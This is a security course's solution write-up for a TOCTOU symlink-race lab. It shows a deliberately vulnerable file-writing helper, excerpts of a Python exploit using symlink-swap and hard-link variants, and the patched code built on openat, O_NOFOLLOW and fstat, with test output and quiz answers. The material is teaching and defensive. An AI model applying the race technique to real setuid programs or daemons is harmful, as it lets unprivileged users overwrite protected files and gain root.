# Solution — Lab 03.2 TOCTOU symlink race in a "privileged" helper

> **Spoiler warning.** Try the [LAB.md](LAB.md) steps first, especially winning the race by hand in two terminals — it makes the window real.
>
> **Time to follow along:** 25–40 minutes.
> **Where to run it:** everything runs from `modules/03-linux-os-internals/labs/toctou-symlink/`. Needs `gcc`. Binaries build to `/tmp/`.
>
> **On macOS:** this lab uses Linux semantics (`O_NOFOLLOW`, `openat`, `ELOOP`, `st_nlink`, `fs.protected_*`). Run it in the Linux lab container: `make lab-shell` from the repo root, then `cd /book/modules/03-linux-os-internals/labs/toctou-symlink`. See `00-setup/macos.md`.

---

## 1. The bug in one paragraph

`vulnerable/spoolwrite.c` checks a file **by name**, then opens it **by name again**. It runs `access(path, W_OK)`, `lstat(path)` (regular file? owned by me?), prints `CHECKED`, reads a line from stdin, and only then `open(path, O_WRONLY|O_APPEND)`. Every one of those is a *separate path lookup*, and the filesystem can change between them. This is **time-of-check to time-of-use (TOCTOU)**: an attacker who controls the directory entry swaps the checked file for a **symlink** to a file the helper was never allowed to touch, and the final `open()` follows it. Because the helper blocks on stdin, the race window is as long as the attacker wants — the exploit is deterministic. In a program that genuinely runs as root (setuid, or a daemon), this means an unprivileged caller gets root to write into any file.

---

## 2. Background you need

Read the **Module 03 README** on filesystem semantics and the TOCTOU section. Core ideas:

- A **pathname** is not a handle to a file. Each syscall that takes a path (`access`, `lstat`, `open`) re-resolves it from scratch, walking the directory entries *at that instant*. Two calls with the same string can hit two different inodes.
- A **file descriptor** *is* a stable handle (an "open file description"). Once `open`/`openat` returns an fd, it refers to one inode forever, no matter how the directory entry changes afterwards.
- `O_NOFOLLOW` makes `open` fail with `ELOOP` if the final component is a symlink.
- A **hard link** is a second name for the same inode. `lstat` on it reports a normal file owned by the inode's owner, so owner/type checks pass — only `st_nlink > 1` reveals it. (`fs.protected_hardlinks=1` stops unprivileged users from hard-linking files they don't own; the patch checks `st_nlink` anyway.)
- `access()` checks with the **real** uid (for setuid programs) — and is itself a classic TOCTOU trap, because it's a name-based check separate from the open.

---

## 3. Step-by-step walkthrough

All commands run from the lab directory:

```bash
cd modules/03-linux-os-internals/labs/toctou-symlink
```

### Step 1 — Build and use it normally

```bash
gcc -O0 -o /tmp/spool-vuln vulnerable/spoolwrite.c
gcc -O0 -o /tmp/spool-patched patched/spoolwrite.c
mkdir -p /tmp/s && : > /tmp/s/me.log && echo hi | /tmp/spool-vuln /tmp/s me.log && cat /tmp/s/me.log
```

Real output:

```
CHECKED /tmp/s/me.log
WROTE
hi
```

Normal operation: it checks `me.log`, reads `hi` from stdin, appends it. The three lookups all hit the same real file, so nothing is wrong *yet*.

### Step 2 — Find the three lookups

In `vulnerable/spoolwrite.c`, the path string `path` is resolved by the kernel **three** times:

```c
if (access(path, W_OK) != 0) ...     // lookup #1 (time of CHECK)
if (lstat(path, &st) != 0) ...       // lookup #2 (time of CHECK)
...
int fd = open(path, O_WRONLY | O_APPEND);   // lookup #3 (time of USE)  ← BUG
```

Between #2 and #3 the helper does `fgets(line, ..., stdin)` — it *blocks*. That pause is the attacker's window.

### Step 3 — Win the race (automated)

```bash
python3 exploit/race.py /tmp/spool-vuln
```

Real output:

```
  [swap    ] helper: CHECKED /tmp/tmpbwk6zl2u/spool/me.log | WROTE -> protected file MODIFIED
  [symlink ] helper: - | refused: not a regular file -> protected file untouched
  [hardlink] helper: CHECKED /tmp/tmpwn6hflsh/spool/me.log | WROTE -> protected file MODIFIED
EXPLOIT SUCCEEDED: helper wrote outside the file it checked
```

**What each variant shows:**

- **swap** — the classic TOCTOU. A real `me.log` passes all the checks; then, after `CHECKED`, the exploit deletes it and drops a symlink to `protected/app.conf`; the final `open()` follows the symlink. The helper writes into a file it never validated. **MODIFIED.**
- **symlink** (pre-placed) — `me.log` is *already* a symlink when the helper starts, so `lstat` (which does **not** follow symlinks) sees `S_IFLNK` and refuses: `not a regular file`. **untouched.** This is the one case the vulnerable helper *does* catch — which is exactly why the swap is needed.
- **hardlink** — `me.log` is a second name for the same inode as `app.conf`. `lstat` reports a regular file owned by you, so every check passes, and the write lands on the shared inode. **MODIFIED.**

**Under the hood — the swap:**

```
 time ──────────────────────────────────────────────────────────▶
 helper:  access(me.log) ✓   lstat(me.log) ✓   [blocked on stdin]      open(me.log) ──┐
                                                       │                               │ follows symlink
 attacker:                                     rm me.log; ln -s app.conf me.log        ▼
                                                                              writes into protected/app.conf
          └──────── me.log = real file ───────┘└──── me.log = symlink ───────┘
                    (time of CHECK)                    (time of USE)
```

### Step 4 — Patch and re-run

```bash
python3 exploit/race.py /tmp/spool-patched
```

Real output — three *different* refusals, one per attack:

```
  [swap    ] helper: CHECKED /tmp/tmp2ykmrb1t/spool/me.log | WROTE -> protected file untouched
  [symlink ] helper: - | openat (symlinks refused): Too many levels of symbolic links -> protected file untouched
  [hardlink] helper: - | refused: file has 2 links -> protected file untouched
EXPLOIT FAILED: protected file untouched in all variants
```

- **swap** — the helper still prints `CHECKED` and `WROTE`, but the protected file is **untouched**: it wrote through the *fd it opened before the swap*, which still points at the original `me.log`. The swap changed the directory entry, not the open file.
- **symlink** — `openat(..., O_NOFOLLOW)` refuses to follow the symlink: `ELOOP` → "Too many levels of symbolic links".
- **hardlink** — `fstat` on the held fd shows `st_nlink == 2`, so it refuses: "file has 2 links".

---

## 4. The exploit, explained line by line

`exploit/race.py` runs the helper and acts *inside* the check/use window. The window hook is wired to the moment the helper prints `CHECKED`:

```python
first = p.stdout.readline().decode().strip()
if first.startswith("CHECKED") and before_payload:
    before_payload()                  # act inside the check/use window
...
out, err = p.communicate(PAYLOAD, timeout=5)   # NOW send the stdin line → triggers the open
```

The swap itself is two syscalls — delete the checked file, replace it with a symlink to the target:

```python
def swap():
    os.unlink(log)
    os.symlink(target, log)
```

The hard-link variant needs no race at all, because the checks never distinguish it:

```python
else:  # hardlink
    os.link(target, log)        # me.log and app.conf are now the same inode
    first, rest = run(helper, spool)
```

Success is decided by reading the protected file and checking for the payload:

```python
with open(target, "rb") as f:
    hit = PAYLOAD in f.read()
```

The deterministic window (blocking on stdin) is a teaching simplification. The LAB.md stretch goals have you remove it and win the microsecond race with a tight `renameat2(RENAME_EXCHANGE)` loop — same bug, harder timing.

---

## 5. The fix, explained

The rule: **check the object you will use, not the name you looked up earlier.** Vulnerable vs patched:

```c
/* vulnerable: name resolved three times */        /* patched: one object, held by fd */
access(path, W_OK);                                 int dirfd = open(argv[1],
lstat(path, &st);           // name lookup              O_RDONLY|O_DIRECTORY|O_NOFOLLOW|O_CLOEXEC);
/* ... window ... */                                int fd = openat(dirfd, argv[2],
int fd = open(path, ...);   // name lookup AGAIN        O_WRONLY|O_APPEND|O_NOFOLLOW|O_CLOEXEC);
                                                    fstat(fd, &st);            // check what we HOLD
                                                    if (!S_ISREG(st.st_mode) ||
                                                        st.st_uid != getuid() ||
                                                        st.st_nlink != 1) refuse();
                                                    /* ... window ... */
                                                    write(fd, line, len);      // SAME object
```

Each change maps to one attack:

1. **`open(dir, O_DIRECTORY|O_NOFOLLOW)` then `openat(dirfd, name, ...)`** — the spool directory is opened once; all lookups are relative to that fd. Swapping a *parent directory* after this can't redirect the helper. The single-component `name` (no `/`, no `.`/`..`) means `openat` can't walk elsewhere.
2. **`O_NOFOLLOW` on the `openat`** — if `name` is a symlink at open time, it fails with `ELOOP`. Defeats both the pre-placed symlink and the swapped-in symlink.
3. **`fstat(fd)` instead of `lstat(path)`** — the checks now run against the inode the fd *holds*, not a name that gets re-resolved. After `openat` returns, no directory change can alter what `fd` points at, so the swap writes to the original file (untouched target).
4. **`st_nlink != 1`** — rejects a file with more than one name, closing the hard-link attack that passes owner/type checks.

Because the write goes through the **same fd** that was checked, check and use finally refer to the same kernel object. The window still exists, but there's nothing an attacker can change through it.

**What the patch does NOT cover.** A writer that *already* holds the file open before the helper starts; filesystems where uid checks are meaningless (some network/FUSE mounts). And in a real setuid helper you'd also **drop to the caller's uid** (`setresuid`/`setfsuid`) around the open so the kernel's own permission check applies — stronger than any `access()`-style emulation. Defence in depth: set the kernel sysctls `fs.protected_symlinks=1`, `fs.protected_hardlinks=1`, `fs.protected_regular=2`.

---

## 6. Verify

```bash
bash test.sh
```

Real output:

```
== sanity: patched helper appends to a normal file ==
  ok
== vulnerable ==
  [swap    ] ... -> protected file MODIFIED
  [symlink ] ... refused: not a regular file -> protected file untouched
  [hardlink] ... -> protected file MODIFIED
EXPLOIT SUCCEEDED: helper wrote outside the file it checked
== patched ==
  [swap    ] ... -> protected file untouched
  [symlink ] ... openat (symlinks refused): Too many levels of symbolic links -> protected file untouched
  [hardlink] ... refused: file has 2 links -> protected file untouched
EXPLOIT FAILED: protected file untouched in all variants
PASS
```

Exit code 0. The sanity line proves the patched helper still does its real job (appending to a genuine file).

---

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| Swap "fails" against the vulnerable helper | You sent the payload before swapping | Swap *after* the helper prints `CHECKED`; `race.py`'s hook does this for you |
| Pre-placed symlink isn't caught by the vulnerable helper | It should be — `lstat` catches it | If it isn't, you built the patched binary by mistake |
| Hard-link variant errors with `EPERM` on `os.link` | `fs.protected_hardlinks=1` and you don't own the target | Expected on hardened kernels; the lab's target is owned by you, so it works here |
| Patched helper rejects a *legitimate* file with "2 links" | The real file genuinely has a hard link | By design — a spool file should have exactly one name; investigate the extra link |
| `openat (symlinks refused): Too many levels of symbolic links` on a normal run | `me.log` is actually a symlink | That's the `ELOOP` refusal working; use a regular file |
| Manual two-terminal race never wins | Window too short / typed too fast | The vulnerable helper blocks on stdin — do the `rm`+`ln -s` *before* you type the line |

---

## 8. Check your understanding

<details><summary>1. Why does using a file descriptor instead of a path close the TOCTOU window?</summary>

A path is re-resolved on every syscall, so two lookups of the same string can hit different inodes. A file descriptor is a stable handle to one open file description — once `openat` returns, the fd refers to that exact inode permanently. Checking (`fstat`) and using (`write`) the *same fd* means check and use can't diverge, no matter how the directory entry changes.
</details>

<details><summary>2. The vulnerable helper catches the pre-placed symlink but not the swap. Why?</summary>

`lstat` does not follow symlinks, so when `me.log` is *already* a symlink at check time, `lstat` sees `S_IFLNK` and the helper refuses. The swap defeats this by presenting a *real* file at check time (passes `lstat`) and only turning it into a symlink during the stdin window, before the final `open` (which *does* follow symlinks).
</details>

<details><summary>3. Why does the hard-link attack work with no race at all?</summary>

A hard link is a second name for the same inode. `lstat` on it reports a regular file owned by the inode's owner, so the type and owner checks pass immediately — there's nothing time-dependent to race. The only tell is `st_nlink > 1`, which the vulnerable helper never checks and the patched one does.
</details>

<details><summary>4. What does `O_NOFOLLOW` do, and which two attack variants does it stop?</summary>

`O_NOFOLLOW` makes `open`/`openat` fail with `ELOOP` if the final path component is a symlink. It stops both the pre-placed symlink and the swapped-in symlink, because in both cases the component the helper opens is a symlink at open time.
</details>

<details><summary>5. The patch opens the directory with `O_DIRECTORY|O_NOFOLLOW` and then uses `openat`. What class of attack does *that* specifically defend against?</summary>

Parent-directory swaps. If the helper re-resolved the full path `spool/me.log` each time, an attacker could swap the `spool` directory itself for a symlink to somewhere else. By opening `spool` once into `dirfd` and doing all lookups relative to it with a single-component name, a later change to the `spool` path can't redirect the helper. For deeper nested paths you'd use `openat2()` with `RESOLVE_BENEATH | RESOLVE_NO_SYMLINKS`.
</details>
